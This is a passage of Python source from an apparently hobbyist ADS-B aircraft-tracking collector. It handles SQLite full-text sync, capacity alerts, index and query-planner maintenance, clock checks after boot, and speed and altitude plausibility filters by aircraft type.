        # "United Airlines" we need the full name tokenized into FTS.
        # Pull dirty rows, build the enriched string per row, and
        # bulk-insert. Couldn't do this in pure SQL because the
        # AIRLINES dictionary lives in Python.
        from designators import fts_operator_string
        dirty_rows = conn.execute("""
            SELECT rowid, icao, registration, last_callsign,
                   aircraft_type, aircraft_type_desc, operator, country
            FROM seen_aircraft WHERE fts_dirty = 1
        """).fetchall()
        if dirty_rows:
            enriched = [
                (r[0], r[1], r[2], r[3], r[4], r[5],
                 fts_operator_string(r[6]), r[7])
                for r in dirty_rows
            ]
            conn.executemany("""
                INSERT INTO seen_aircraft_fts (
                    rowid, icao, registration, last_callsign,
                    aircraft_type, aircraft_type_desc, operator, country
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """, enriched)
        conn.execute("UPDATE seen_aircraft SET fts_dirty = 0 WHERE fts_dirty = 1")
        return n
    except Exception as e:
        # Don't kill the collector cycle for an FTS sync failure. Log
        # and proceed — the dirty rows stay flagged and will be picked
        # up on the next cycle.
        logger.warning(f"FTS5 flush failed (will retry next cycle): {e}")
        return 0


def check_capacity_alerts(config: Dict[str, Any]) -> None:
    """v2.50.31: evaluate capacity thresholds and fire/recover alerts.

    Called once per poll cycle (rate-limited to CAPACITY_CHECK_INTERVAL_SEC
    so a sub-60s poll cadence doesn't multiply the work). Pulls fresh
    metrics from capacity._compute_capacity_metrics(), runs them through
    the state machine in capacity.evaluate_capacity_alerts(), and
    dispatches notifications via _safe_notify() if the state machine
    returns an action.

    Never raises — capacity probing failures must not break the
    collector. A best-effort try/except wraps the body, errors logged
    at warning level."""
    global _capacity_state, _last_capacity_check_ts
    try:
        now = time.time()
        if now - _last_capacity_check_ts < CAPACITY_CHECK_INTERVAL_SEC:
            return
        _last_capacity_check_ts = now

        notif_cfg = (config.get("notifications") or {})
        capacity_cfg = (notif_cfg.get("capacity") or {})

        # Master event-enabled gate. Even if capacity alerts are
        # configured, the user can disable the whole event in
        # notifications.events. We honor that here so we don't
        # uselessly probe disk on a system where alerts are off.
        events_cfg = (notif_cfg.get("events") or {})
        if events_cfg.get("capacity_low") is False:
            return

        from capacity import _compute_capacity_metrics, evaluate_capacity_alerts

        db_path = config["data"]["db_file"]
        retention_days = config.get("retention", {}).get("all_days", 30)
        metrics = _compute_capacity_metrics(db_path, retention_days)

        new_state, action = evaluate_capacity_alerts(metrics, capacity_cfg, _capacity_state)
        _capacity_state = new_state

        if action is None:
            return

        # Compose the notification message. Same shape for fire and
        # recovered — current numbers, why we're alerting (or that we
        # cleared), and a pointer at where to fix it.
        kind = action["kind"]
        size = metrics.get("db_size_mb")
        growth = metrics.get("mb_per_day")
        retention = metrics.get("retention_days")
        projected = metrics.get("projected_settled_mb")
        free = action.get("disk_free_mb")
        total = action.get("disk_total_mb")
        floor = action.get("free_floor_mb")
        headroom = action.get("headroom")

        def fmt_mb(mb):
            if mb is None: return "—"
            if mb >= 1024: return f"{mb/1024:.1f} GB"
            if mb >= 100:  return f"{round(mb)} MB"
            return f"{mb:.1f} MB"

        body_lines = [
            f"Current size:    {fmt_mb(size)}",
            f"Daily growth:    {fmt_mb(growth)}/day",
            f"Retention:       {retention} days",
            f"Projected:       {fmt_mb(projected)}",
            f"Free disk:       {fmt_mb(free)}" + (f" of {fmt_mb(total)}" if total else ""),
            f"Headroom:        {headroom:.2f}×" if headroom is not None else "Headroom:        —",
        ]

        if kind == "fire":
            title = "Aerodrome capacity warning"
            body_lines.append("")
            body_lines.append(f"Reason: {action['reason']}")
            body_lines.append("")
            body_lines.append("Adjust retention in Configuration → Retention,")
            body_lines.append("or free disk space outside Aerodrome.")
            _safe_notify(
                "capacity_low",
                title,
                "\n".join(body_lines),
                priority="high",
                tags=["warning"],
                click_route="status",
            )
        else:  # recovered
            title = "Aerodrome capacity recovered"
            body_lines.append("")
            body_lines.append("Capacity is back within configured thresholds.")
            _safe_notify(
                "capacity_recovered",
                title,
                "\n".join(body_lines),
                priority="default",
                tags=["white_check_mark"],
                click_route="status",
            )
    except Exception as e:
        logger.warning("Capacity alert check failed (ignoring): %s", e)


# Indexes that only make reads faster. Not a schema migration, on purpose: a
# migration runs before the web UI starts and a failed one stops Aerodrome, and these
# take a while on a big database, need disk space, and Aerodrome works without them.
# (name, what it indexes, the index it replaces). Dropped in the same transaction.
LOOKUP_INDEXES = (
    # One aircraft's latest sightings, its positions over a window, its drill pages.
    ("idx_all_icao_seen", "all_sightings(icao, seen_at)", "idx_all_icao"),
    # One aircraft's sightings in a date range, for Search's sort by Sightings,
    # without reading the table's rows.
    ("idx_hourly_icao_sum", "sightings_hourly(icao, hour_bucket, sighting_count)", None),
)
# A build needs the index, its sort files and its WAL at once: about 3 x 23 bytes a
# row (measured: 222 MB on 11.5M rows), and some room left over.
_INDEX_BUILD_BYTES_PER_ROW = 70
_INDEX_BUILD_SPARE_BYTES = 256 * 1024 * 1024


def analyze_db(conn: sqlite3.Connection, target: str = "") -> None:
    """ANALYZE, and keep the planner from skip-scanning LOOKUP_INDEXES. With numbers
    for them it would seek them once per aircraft to answer a date range: 40 ms where
    idx_all_seen_icao takes 0.1 ms. ANALYZE rewrites sqlite_stat1, so every ANALYZE
    goes through here. One transaction, so no connection can load the numbers without
    the mark. Also notes the size of each table it analyzed (target: a table, or ""
    for all), for refresh_query_planner_stats."""
    if not conn.in_transaction:
        conn.execute("BEGIN")
    conn.execute(f"ANALYZE {target}".strip())
    names = [entry[0] for entry in LOOKUP_INDEXES]
    conn.execute(f"UPDATE sqlite_stat1 SET stat = stat || ' noskipscan' "
                 f"WHERE idx IN ({','.join('?' * len(names))}) AND stat NOT LIKE '%noskipscan%'", names)
    sizes = _stats_rows(conn) if target else {}      # a full ANALYZE starts the record afresh
    sizes.update(_table_rows(conn, [target] if target else None))
    conn.execute("CREATE TABLE IF NOT EXISTS _aerodrome_meta (key TEXT PRIMARY KEY, value TEXT NOT NULL)")
    conn.execute("INSERT OR REPLACE INTO _aerodrome_meta (key, value) VALUES (?, ?)",
                 (STATS_ROWS_KEY, json.dumps(sizes, sort_keys=True)))
    conn.commit()


def _drop_old_index(conn: sqlite3.Connection, name: str) -> None:
    """DROP INDEX IF EXISTS for an index a newer release no longer needs, saying so first
    when it's big. Dropping an index frees every page of it, which reads all of it, and
    init_db runs before the web UI starts: idx_all_seen on 25M sightings took 2-3 minutes
    on a Raspberry Pi's SD card with nothing in the log."""
    row = conn.execute("SELECT tbl_name FROM sqlite_master WHERE type = 'index' AND name = ?",
                       (name,)).fetchone()
    if not row:
        return
    rows = _table_rows(conn, [row[0]]).get(row[0], 0)
    if rows > 100_000:
        logger.warning(f"Removing the unused index {name} on {rows:,} rows, once. "
                       f"The web UI starts when it's done.")
    conn.execute(f"DROP INDEX IF EXISTS {name}")


def _table_rows(conn: sqlite3.Connection, names: Optional[List[str]] = None) -> Dict[str, int]:
    """Each table's rows from its rowids, MAX - MIN + 1 (0 when empty): two index seeks,
    where COUNT(*) reads the whole table. Exact for tables whose rows arrive in order and
    leave oldest-first, as the sightings tables' do; elsewhere a steady stand-in, which is
    all a size-change check needs. Left out: virtual tables and their shadow tables (FTS5
    packs segment numbers into its rowids, so a span means nothing, and FTS5 reads them by
    key, never by a plan), tables without rowids, a name that isn't a table, and
    _aerodrome_meta (a few keys, rewritten in place: its rowids only climb)."""
    if names is None:
        tables = conn.execute("SELECT name, COALESCE(sql, '') FROM sqlite_master "
                              "WHERE type = 'table' AND name NOT LIKE 'sqlite\\_%' ESCAPE '\\'").fetchall()
        virtual = [name + "_" for name, sql in tables if sql.upper().startswith("CREATE VIRTUAL")]
        names = [name for name, sql in tables
                 if not sql.upper().startswith("CREATE VIRTUAL") and not name.startswith(tuple(virtual))
                 and name != "_aerodrome_meta"]
    rows = {}
    for name in names:
        try:
            # Two SELECTs: MAX(rowid) - MIN(rowid) in one would lose SQLite's min/max
            # shortcut and scan the table.
            hi = conn.execute(f'SELECT MAX(rowid) FROM "{name}"').fetchone()[0]
            lo = conn.execute(f'SELECT MIN(rowid) FROM "{name}"').fetchone()[0]
        except sqlite3.OperationalError:
            continue
        rows[name] = hi - lo + 1 if hi is not None else 0
    return rows


def _stats_rows(conn: sqlite3.Connection) -> Dict[str, int]:
    """The rows each table had at its last ANALYZE, as analyze_db noted them."""
    try:
        row = conn.execute("SELECT value FROM _aerodrome_meta WHERE key = ?", (STATS_ROWS_KEY,)).fetchone()
        sizes = json.loads(row[0]) if row else {}
    except (sqlite3.OperationalError, ValueError):
        return {}
    return {k: v for k, v in sizes.items() if isinstance(v, int)} if isinstance(sizes, dict) else {}


def _tables_due_for_stats(conn: sqlite3.Connection) -> List[Tuple[str, int]]:
    """(table, its rows at its last ANALYZE) for each table whose size has changed by
    STATS_REANALYZE_FACTOR either way since then. Sizes are rowid spans (_table_rows);
    a table last analyzed by a release before v3.4.190 has none noted, so the row count
    in its sqlite_stat1 numbers stands in. Where rows are replaced in place (one row per
    aircraft a day, rewritten each poll) the span runs far ahead of the rows: that table
    is analyzed once after the upgrade, then its span holds steady."""
    sizes = _stats_rows(conn)
    counted = _stat1_rows(conn)
    due = []
    for table, now in _table_rows(conn).items():
        then = sizes.get(table, counted.get(table, 0))
        if max(now, then) >= STATS_MIN_ROWS and max(now, then) >= STATS_REANALYZE_FACTOR * min(now, then):
            due.append((table, counted.get(table, 0)))
    return due


def _stat1_rows(conn: sqlite3.Connection) -> Dict[str, int]:
    """Each table's rows when it was last analyzed, from sqlite_stat1 (the first number
    of each of its rows; the largest, in case an index were partial)."""
    counted: Dict[str, int] = {}
    try:
        for tbl, stat in conn.execute("SELECT tbl, stat FROM sqlite_stat1"):
            try:
                counted[tbl] = max(int(str(stat).split()[0]), counted.get(tbl, 0))
            except (ValueError, IndexError):
                pass
    except sqlite3.OperationalError:     # never analyzed: no sqlite_stat1 yet
        pass
    return counted


# A computer with no battery-backed clock can start with the wrong time until it
# reaches a time server, and a row keeps the time it was written with. So just after
# a boot, a clock earlier than the newest row waits to be set before anything is
# stored. Most boots never get here, and neither does a restart later on: a row from
# a clock that was once ahead can't hold up every restart. The limit keeps a machine
# that never reaches a time server collecting.
CLOCK_WAIT_MAX_SEC = 600
CLOCK_WAIT_STEP_SEC = 5
CLOCK_BEHIND_MARGIN_SEC = 60
CLOCK_JUST_BOOTED_SEC = 900


def _seconds_since_boot() -> Optional[float]:
    try:
        with open("/proc/uptime") as f:
            return float(f.read().split()[0])
    except (OSError, ValueError, IndexError):
        return None


def wait_for_plausible_clock(db_path: str) -> None:
    """Hold off collecting while the clock is obviously unset. Never raises."""
    uptime = _seconds_since_boot()
    if uptime is None or uptime >= CLOCK_JUST_BOOTED_SEC:
        return
    try:
        conn = _open_db_conn(db_path)
        try:
            newest = conn.execute("SELECT MAX(seen_at) FROM all_sightings").fetchone()[0]
        finally:
            conn.close()
    except sqlite3.Error as e:
        logger.debug(f"Clock check skipped: {e}")
        return
    if not newest or time.time() >= newest - CLOCK_BEHIND_MARGIN_SEC:
        return
    logger.warning(f"The system clock reads earlier than the newest sighting by "
                   f"{newest - time.time():,.0f}s, so it may not be set yet. Collection "
                   f"waits for it, for up to {CLOCK_WAIT_MAX_SEC // 60} minutes.")
    started = time.monotonic()
    with _maintenance("clock"):
        while time.time() < newest - CLOCK_BEHIND_MARGIN_SEC:
            if time.monotonic() - started >= CLOCK_WAIT_MAX_SEC:
                logger.warning("The system clock still reads earlier than the newest sighting. "
                               "Collecting anyway, with the time it has.")
                return
            time.sleep(CLOCK_WAIT_STEP_SEC)
    logger.info("The system clock is set. Collection starts.")


def ensure_lookup_indexes(db_path: str) -> None:
    """Build any missing LOOKUP_INDEXES. The collector calls this before its first
    poll, so the web UI is already up (reads go on during a build in WAL mode) and
    collection resumes when it's done. Instant on a new install. Never raises: on any
    failure the database is as it was, and the next start tries again."""
    try:
        conn = sqlite3.connect(db_path, timeout=_STARTUP_DB_TIMEOUT)
    except sqlite3.Error as e:
        logger.warning(f"Could not check indexes ({e}); trying again at the next start")
        return
    try:
        have = {r[0] for r in conn.execute("SELECT name FROM sqlite_master WHERE type = 'index'")}
        # An older release's start after a downgrade brings a replaced index back.
        for name, _target, replaces in LOOKUP_INDEXES:
            if name in have and replaces in have:
                conn.execute(f"DROP INDEX IF EXISTS {replaces}")
                conn.commit()
        missing = [entry for entry in LOOKUP_INDEXES if entry[0] not in have]
        if not missing:
            return
        # Sort on disk: the tuning profiles' in-memory temp store would hold every
        # row of the sort in RAM.
        conn.execute("PRAGMA temp_store = FILE")
        conn.execute("PRAGMA cache_size = -65536")
        with _maintenance("index"):
            _build_indexes(conn, db_path, missing)
    except (sqlite3.Error, OSError) as e:
        logger.warning(f"Could not build an index ({e}). Searches and aircraft pages work "
                       f"without it, more slowly. Trying again at the next start.")
    finally:
        conn.close()


def _build_indexes(conn, db_path, missing):
    """ensure_lookup_indexes' builds, one index at a time."""
    for name, target, replaces in missing:
        table = target.split("(")[0]
        rows = conn.execute(f"SELECT COALESCE(MAX(rowid), 0) FROM {table}").fetchone()[0]
        free = shutil.disk_usage(os.path.dirname(os.path.abspath(db_path))).free
        if free < rows * _INDEX_BUILD_BYTES_PER_ROW + _INDEX_BUILD_SPARE_BYTES:
            logger.warning(f"Not building index {name}: only {free // (1024 * 1024)} MB free. "
                           f"Searches and aircraft pages work without it, more slowly. "
                           f"Trying again at the next start.")
            continue
        if rows > 100_000:
            logger.warning(f"Building index {name} on {rows:,} rows, once. The web UI stays up; "
                           f"collection pauses until it's done.")
        started = time.time()
        conn.execute("BEGIN IMMEDIATE")
        try:
            conn.execute(f"CREATE INDEX IF NOT EXISTS {name} ON {target}")
            if replaces:
                conn.execute(f"DROP INDEX IF EXISTS {replaces}")
            conn.commit()
        except BaseException:
            conn.rollback()
            raise
        # The planner needs numbers for the new index straight away.
        conn.execute(f"PRAGMA analysis_limit = {STATS_OPTIMIZE_ANALYSIS_LIMIT}")
        analyze_db(conn, table)
        conn.execute("PRAGMA wal_checkpoint(TRUNCATE)").fetchall()
        logger.info(f"Index {name} built in {time.time() - started:.1f}s")


def refresh_query_planner_stats(config: Dict[str, Any]) -> None:
    """Keep SQLite's query-planner statistics in step with the tables (v3.4.53, v3.4.190).

    Called once per poll cycle. At the first poll after a start, and then every
    STATS_OPTIMIZE_INTERVAL_SEC, it compares each table's size with its size at its
    last ANALYZE (a few index seeks) and analyzes only the tables that have doubled or
    halved, sampled. ANALYZE is not cheap on a big table even sampled (see the comment
    at STATS_OPTIMIZE_INTERVAL_SEC), and it holds the write lock, so collection waits
    while it runs. Never raises — a stats-refresh failure must not break the collector."""
    global _last_stats_optimize_ts
    try:
        now = time.time()
        if now - _last_stats_optimize_ts < STATS_OPTIMIZE_INTERVAL_SEC:
            return
        _last_stats_optimize_ts = now

        db_path = config["data"]["db_file"]
        conn = _open_db_conn(db_path)
        try:
            due = _tables_due_for_stats(conn)
            if due:
                conn.execute(f"PRAGMA analysis_limit={STATS_OPTIMIZE_ANALYSIS_LIMIT}")
            for table, before in due:
                if before >= STATS_BIG_TABLE_ROWS:
                    logger.info(f"Updating query-planner statistics for {table}, which had {before:,} "
                                f"rows when they were last taken. Collection pauses until it's done.")
                t0 = time.time()
                with _maintenance("stats"):
                    analyze_db(conn, table)
                logger.info("Query-planner stats refreshed for %s: %s rows (sampled ANALYZE, %.2fs)",
                            table, f"{_stat1_rows(conn).get(table, 0):,}", time.time() - t0)
        finally:
            conn.close()
    except Exception as e:
        logger.warning("Query-planner stats refresh failed (ignoring): %s", e)


# =============================================================================
# Stats quality filters
# =============================================================================
# Ceilings by type: speed_ceiling_for_type and altitude_is_plausible.
# Housed here in collector.py so both the collector (for real-time
# all-time-record updates) and the server (for today's-extremes cards
# and drill queries) can apply consistent filtering. Defined once.
#
# The problem these filters solve:
#   - Fastest: transponder glitches occasionally report 1000+ kt for
#     commercial airframes that physically max out around 500 kt.
#   - Highest: the same glitches report 100,000+ ft for a turboprop whose
#     ceiling is about 30,000 ft.
#   - Slowest: airport service vehicles and stopped aircraft broadcast
#     ADS-B too, producing "slowest: 1 kt" readings.
#   - Longest track: MIN→MAX per icao doesn't detect gaps, so an ICAO
#     that appeared at 01:00 and reappeared at 23:00 would show as
#     "22h continuous track" when in reality nothing of the sort.
#   - All extremes: TIS-B / MLAT pseudo-targets (ICAOs starting with '~'
#     in dump1090's convention) often have incomplete or inaccurate data
#     relayed from ATC rather than broadcast directly.

# Curated set of ICAO type codes for aircraft that physically cannot exceed
# ~650 kt ground speed in normal operation. When a speed > 700 kt is
# reported for one of these types, it's almost certainly bad data and
# gets filtered out. Aircraft types NOT in this set (unknown types,
# fighters, test aircraft, anything military-adjacent) get a permissive
# 1500 kt ceiling so we don't clamp a legitimately-fast F-22.
SUBSONIC_AIRFRAMES = frozenset({
    # Airbus commercial
    "A19N", "A20N", "A21N", "A318", "A319", "A320", "A321",
    "A306", "A30B", "A310", "A332", "A333", "A338", "A339",
    "A342", "A343", "A345", "A346", "A359", "A35K", "A388",
    # Boeing commercial (excluding supersonic B-1 bomber which shares prefix)
    "B712", "B721", "B722",
    "B731", "B732", "B733", "B734", "B735", "B736", "B737", "B738", "B739",
    "B73J", "B73M", "B38M", "B39M", "B3XM",
    "B741", "B742", "B743", "B744", "B748",
    "B752", "B753",
    "B762", "B763", "B764",
    "B772", "B773", "B77L", "B77W", "B778", "B779",
    "B788", "B789", "B78X",
    # Embraer
    "E135", "E145", "E170", "E175", "E190", "E195", "E290", "E295",
    "E50P", "E545", "E55P", "E75L", "E75S",
    # Bombardier / Canadair
    "CRJ1", "CRJ2", "CRJ7", "CRJ9", "CRJX",
    "BCS1", "BCS3",
    "CL30", "CL35", "CL60", "CL64", "CL65",
    "GLF4", "GLF5", "GLF6", "G150", "G280", "GALX",
    "GL5T", "GL7T",
    # De Havilland / Dash
    "DH8A", "DH8B", "DH8C", "DH8D",
    # ATR
    "AT43", "AT45", "AT46", "AT72", "AT75", "AT76",
    # McDonnell Douglas
    "MD11", "MD81", "MD82", "MD83", "MD87", "MD88", "MD90",
    "DC9", "DC91", "DC93", "DC94", "DC95",
    # Cessna GA / bizjets (all subsonic)
    "C172", "C177", "C182", "C206", "C208", "C210",
    "C25A", "C25B", "C25C", "C25M", "C500", "C510", "C525", "C550",
    "C551", "C560", "C56X", "C650", "C680", "C68A", "C700", "C750",
    # Beechcraft GA
    "BE20", "BE30", "BE33", "BE35", "BE36", "BE40", "BE55", "BE58",
    "BE60", "BE76", "BE99", "BE9L", "BE9T",
    # Piper GA
    "P28A", "P28B", "P28R", "P28T", "P32R", "P32T", "PA31", "PA46",
    # Other common GA / light twins
    "SR20", "SR22", "M20P", "M20T", "DA40", "DA42", "DA62",
    # Dassault bizjets (subsonic)
    "F2TH", "F7X", "F8X", "F900", "FA7X", "FA10", "FA20", "FA50", "FA90",
    "FA8X", "F50", "F100", "F70", "F27", "F28",
    # Hawker / BAe
    "H25A", "H25B", "H25C", "HA4T",
    # Learjet (subsonic)
    "LJ24", "LJ25", "LJ31", "LJ35", "LJ40", "LJ45", "LJ55", "LJ60", "LJ75",
    # Pilatus
    "PC12", "PC24", "PC6T", "PC7", "PC9",
    # Common military transports (all subsonic)
    "C5", "C5M", "C17", "C130", "C30J", "C40",
    "KC10", "KC30", "KC35", "KC46", "KC7", "KC97", "KDC1",
    "E3", "E3CF", "E3TF", "E4", "E6", "E737", "E8",
    "P3", "P8", "P3C", "U2",
    # Other heavy jets by their real ICAO codes (all subsonic; B1 and T160 are not, so stay out)
    "A337", "A3ST", "A50", "B2", "B52", "B703", "B74R", "B74S", "BLCF", "C135",
    "DC10", "DC86", "DC87", "E767", "IL62", "K35E", "K35R", "KC2", "KE3", "L101",
    "MYA4", "R135", "SLCH", "W135", "Y20",
    # Tu / Il / An (subsonic)
    "A124", "A148", "A158", "A225", "IL76", "IL86", "IL96",
    "T154", "T204", "T214",
    # Helicopters (definitively cannot exceed 200 kt)
    "A109", "A119", "A139", "A169", "A189",
    "B06", "B212", "B214", "B222", "B230", "B407", "B412", "B429",
    "EC20", "EC25", "EC30", "EC35", "EC55", "EC20T",
    "R22", "R44", "R66",
    "S61", "S76", "S92", "S97",
    "UH1", "UH60", "UH72", "CH47",
    "H47", "H53", "H60", "H64", "H65", "H6", "EC45", "EC75",
})
SUBSONIC_MAX_KT = 700
PERMISSIVE_MAX_KT = 1500  # for unknown types, fighters, etc.
# By engine class, for the thousands of types with no entry below. Generous, to
# leave room for a jet-stream tailwind and for the odd fast or high example of a
# class: warbirds, X3 / S97 / SB1 compounds, an A400M at speed, a Grob Egrett.
CLASS_MAX_KT = {"piston": 500, "turboprop": 650, "helicopter": 280}
CLASS_MAX_FT = {"piston": 50000, "turboprop": 60000, "helicopter": 45000}
SUBSONIC_MAX_FT = 60000  # airliners and business jets top out near 51,000 ft
# In SUBSONIC_AIRFRAMES for its speed, but it does fly at 70,000 ft and above.
NO_ALTITUDE_CEILING = frozenset({"U2"})
MIN_PLAUSIBLE_SPEED_KT = 40  # below this, it's a ground vehicle or parked

# v2.49.2: fine-grained per-type speed ceilings. The 700 kt subsonic cap
# catches airliner-scale glitches (a B763 reporting 1010 kt) but is WAY
# too loose for light GA — a Cessna 172 reporting 696 kt still passes
# through at 700 and wins "fastest ever". These caps are generous
# (roughly 1.5-2x typical cruise to allow tailwind descents) but tight
# enough to reject obvious transponder glitches on small aircraft.
# Types not listed here fall back to SUBSONIC_MAX_KT (if in
# SUBSONIC_AIRFRAMES) or PERMISSIVE_MAX_KT (unknown/military).
TYPE_CEILINGS = {
    # GA piston singles (typical cruise 100-180 kt)
    "C172": 250, "C177": 250, "C182": 260, "C206": 260, "C210": 260,
    "P28A": 250, "P28B": 250, "P28R": 260, "P28T": 270,
    "DA40": 260, "SR20": 260, "SR22": 280,
    "M20P": 280, "M20T": 280,
    "BE33": 260, "BE35": 260, "BE36": 260,
    # GA piston twins (typical cruise ~200 kt)
    "BE55": 300, "BE58": 300, "BE60": 300, "BE76": 260,
    "DA42": 280, "DA62": 300,
    "PA31": 300, "PA46": 320,
    # Turboprops (typical cruise 280-320 kt)
    "C208": 320,
    "PC12": 340, "PC24": 460,  # PC24 is a jet, higher cap
    "BE20": 340, "BE30": 340, "BE99": 340, "BE9L": 340, "BE9T": 340,
    "AT43": 350, "AT45": 350, "AT46": 350, "AT72": 380, "AT75": 380, "AT76": 380,
    "DH8A": 380, "DH8B": 380, "DH8C": 380, "DH8D": 400,
    # Helicopters — actual max ~150 kt; cap generously for outliers/tailwind
    "R22": 180, "R44": 180, "R66": 200,
    "B06": 200, "B212": 200, "B214": 220, "B222": 220, "B230": 220,
    "B407": 220, "B412": 220, "B429": 220,
    "A109": 220, "A119": 220, "A139": 220, "A169": 220, "A189": 220,
    "EC20": 220, "EC25": 220, "EC30": 220, "EC35": 220, "EC55": 220, "EC20T": 220,
    "S61": 220, "S76": 220, "S92": 220, "S97": 240,
    "UH1": 200, "UH60": 220, "UH72": 220, "CH47": 220,
    "H47": 220, "H53": 240, "H60": 220, "H64": 220, "H65": 220, "H6": 220,
    "EC45": 220, "EC75": 220,
    # Note: airliners and bizjets stay at SUBSONIC_MAX_KT (700). They can
    # legitimately hit 600+ kt ground speed with a strong tailwind, so
    # tightening here would reject real records.
}


def speed_ceiling_for_type(aircraft_type: Optional[str]) -> int:
    """Return the maximum plausible ground speed (kt) for an aircraft of
    the given ICAO type.

    Lookup order:
      1. TYPE_CEILINGS — per-type class-appropriate cap (GA singles at
         250 kt, helicopters at 220 kt, etc.)
      2. CLASS_MAX_KT — piston, turboprop or helicopter, for any other type
         of that class
      3. SUBSONIC_MAX_KT (700) — for anything else in SUBSONIC_AIRFRAMES
         (airliners, bizjets)
      4. PERMISSIVE_MAX_KT (1500) — unknown types, fighters, test aircraft

    Used by both the collector's record-update logic and the server's
    stats queries to reject nonsense speed readings like transponder
    glitches. The 250-kt cap on a Cessna 172 means a transponder reading
    696 kt (seen in the wild, Apr 2026) won't set the all-time fastest
    record."""
    t = (aircraft_type or "").strip().upper()
    if t in TYPE_CEILINGS:
        return TYPE_CEILINGS[t]
    cls = _engine_class(t)
    if cls:
        return CLASS_MAX_KT[cls]
    if t in SUBSONIC_AIRFRAMES:
        return SUBSONIC_MAX_KT
    return PERMISSIVE_MAX_KT


def _engine_class(type_code: str) -> Optional[str]:
    """piston, turboprop or helicopter; None for jets and unknown types."""
    if type_code in HELICOPTER_TYPES:
        return "helicopter"
    if type_code in TURBOPROP_TYPES:
        return "turboprop"
    if type_code in PISTON_TYPES:
        return "piston"
    return None


def altitude_ceiling_for_type(aircraft_type: Optional[str]) -> Optional[int]:
    """The highest plausible altitude (ft) for a type, or None for no ceiling.

    Other jets (U-2, Global Hawk, WB-57, fighters), balloons, gliders and
    unknown types have none: they can really be up there, and a blank type
    says nothing about the aircraft."""
    t = (aircraft_type or "").strip().upper()
    if t in NO_ALTITUDE_CEILING:
        return None
    cls = _engine_class(t)
    if cls:
        return CLASS_MAX_FT[cls]
    return SUBSONIC_MAX_FT if t in SUBSONIC_AIRFRAMES else None


def altitude_is_plausible(aircraft_type: Optional[str], feet: float) -> bool:
    cap = altitude_ceiling_for_type(aircraft_type)
    return cap is None or feet <= cap


def _speed_is_plausible(aircraft_type: Optional[str], knots: float) -> bool:
    return 0 < knots <= speed_ceiling_for_type(aircraft_type)


def _known_type(conn, icao: str, aircraft_type: Optional[str]) -> str:
    """The given type, else the aircraft's latest known one: a type can arrive
    after the first readings, once hexdb has answered."""
    if (aircraft_type or "").strip():
        return aircraft_type
    row = conn.execute(
        "SELECT aircraft_type FROM sightings_hourly "
        "WHERE icao = ? AND aircraft_type != '' ORDER BY hour_bucket DESC LIMIT 1",
        (icao,)).fetchone()
    return row[0] if row else ""


# The spike check. A wrong speed is one reading out of line with the aircraft's
# own track (467 -> 963 kt and then gone, 519 -> 1,098 -> 547), and a limit by
# type can't catch one that stays under the limit. A real 660 kt in a jet stream
# holds reading after reading. So a speed only counts toward the fastest record
# and Today's fastest if the reading just before or just after it agrees.
# Identical readings in a row are one reading: the feed keeps an aircraft's
# last speed until a new one arrives, so one bad message is often stored twice
# (539 -> 1,362 -> 1,362 -> 540), and a copy of itself is no evidence.
# Speed only: altitude glitches repeat, so their neighbours agree with them.
SPEED_AGREE_KT = 40
SPEED_AGREE_SEC = 180


def speed_agree_window(poll_interval=None) -> int:
    """How far apart two readings can be and still back each other up: three
    minutes, or two polls on an install that polls more slowly than that."""
    try:
        return max(SPEED_AGREE_SEC, 2 * int(poll_interval))
    except (TypeError, ValueError):
        return SPEED_AGREE_SEC


def _speed_readings(conn, icao: str, hour_bucket: int, window: int) -> List:
    """(seen_at, speed) for the aircraft's hour and the neighbours either side."""
    return conn.execute("""
        SELECT seen_at, speed FROM all_sightings
        WHERE icao = ? AND seen_at >= ? AND seen_at < ?
          AND typeof(speed) IN ('integer', 'real')
        ORDER BY seen_at
    """, (icao, hour_bucket - window, hour_bucket + 3600 + window)).fetchall()


def _reading_agrees(readings: List, i: int, window: int) -> bool:
    """Whether the reading just before or just after this one backs it up. A run
    of the same speed counts as one reading, so its neighbours are the readings
    either side of the run."""
    speed = readings[i][1]
    first = last = i
    while first > 0 and readings[first - 1][1] == speed:
        first -= 1
    while last + 1 < len(readings) and readings[last + 1][1] == speed:
        last += 1
    return ((first > 0 and readings[first][0] - readings[first - 1][0] <= window
             and abs(readings[first - 1][1] - speed) <= SPEED_AGREE_KT)
            or (last + 1 < len(readings) and readings[last + 1][0] - readings[last][0] <= window
                and abs(readings[last + 1][1] - speed) <= SPEED_AGREE_KT))


def _best_agreed(readings: List, hour_bucket: int, aircraft_type: Optional[str],
                 window: int) -> Optional[Tuple[float, int]]:
    best = None
    for i, (at, speed) in enumerate(readings):
        if (hour_bucket <= at < hour_bucket + 3600 and (best is None or speed > best[0])
                and _speed_is_plausible(aircraft_type, speed)
                and _reading_agrees(readings, i, window)):
            best = (speed, at)
    return best


def best_agreed_speed(conn, icao: str, hour_bucket: int, aircraft_type: Optional[str],
                      window: int = SPEED_AGREE_SEC) -> Optional[Tuple[float, int]]:
    """(speed, seen_at) of the aircraft's fastest reading that hour that is within
    its type's limit and backed up by a neighbour, or None. Looks below the hour's
    peak, because a spike at the top can sit above real readings."""
    return _best_agreed(_speed_readings(conn, icao, hour_bucket, window),
                        hour_bucket, aircraft_type, window)


def _prior_speed_agrees(conn, icao: str, speed: float, now: int, window: int) -> bool:
    """Whether the aircraft's previous reading backs up this one. The poll calls
    this only for a reading that would set a record, so a real aircraft confirms
    within one poll and a one-reading glitch never lands or notifies. Earlier
    readings of this same speed are this reading repeated: the one before them
    has to agree, within the window of the first. The record check is rare, and
    the aircraft's previous reading is almost always a different speed, so this
    reads one or two rows."""
    prev = conn.execute("""
        SELECT seen_at, speed FROM all_sightings
        WHERE icao = ? AND seen_at < ?
          AND typeof(speed) IN ('integer', 'real') AND speed != ?
        ORDER BY seen_at DESC LIMIT 1
    """, (icao, now, speed)).fetchone()
    if prev is None or abs(prev[1] - speed) > SPEED_AGREE_KT:
        return False
    first = conn.execute("""
        SELECT MIN(seen_at) FROM all_sightings
        WHERE icao = ? AND seen_at > ? AND seen_at < ?
          AND typeof(speed) IN ('integer', 'real')
    """, (icao, prev[0], now)).fetchone()[0]
    return (now if first is None else first) - prev[0] <= window


def _fastest_stands(conn, icao, known, value, set_at, window) -> bool:
    """Keep a stored fastest unless its own reading is found and nothing backs it
    up. Older than retention there is nothing to look at: a record isn't taken
    away just because it can't be checked any more."""
    if not _speed_is_plausible(known, value):
        return False
    try:
        hour_bucket = int(set_at) // 3600 * 3600
    except (TypeError, ValueError):
        return True
    readings = _speed_readings(conn, icao, hour_bucket, window)
    found = [i for i, (at, speed) in enumerate(readings)
